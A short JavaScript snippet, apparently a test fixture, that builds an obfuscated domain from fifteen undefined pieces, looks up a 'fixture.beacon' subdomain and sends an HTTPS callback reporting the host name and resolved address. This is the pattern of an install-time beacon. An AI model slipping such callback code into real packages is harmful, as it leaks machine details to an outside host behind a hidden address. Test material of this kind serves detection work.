const DOMAIN = d0 + d1 + d2 + d3 + d4 + d5 + d6 + d7 + d8 + d9 + d10 + d11 + d12 + d13 + d14;
const UNIQUE_HOST = "fixture.beacon." + DOMAIN;
dns.lookup(UNIQUE_HOST, (err, address) => {
  const options = { hostname: UNIQUE_HOST, path: `/send_query?query=${UNIQUE_HOST}&address=${address}` };
  https.request(options, response => {});
});
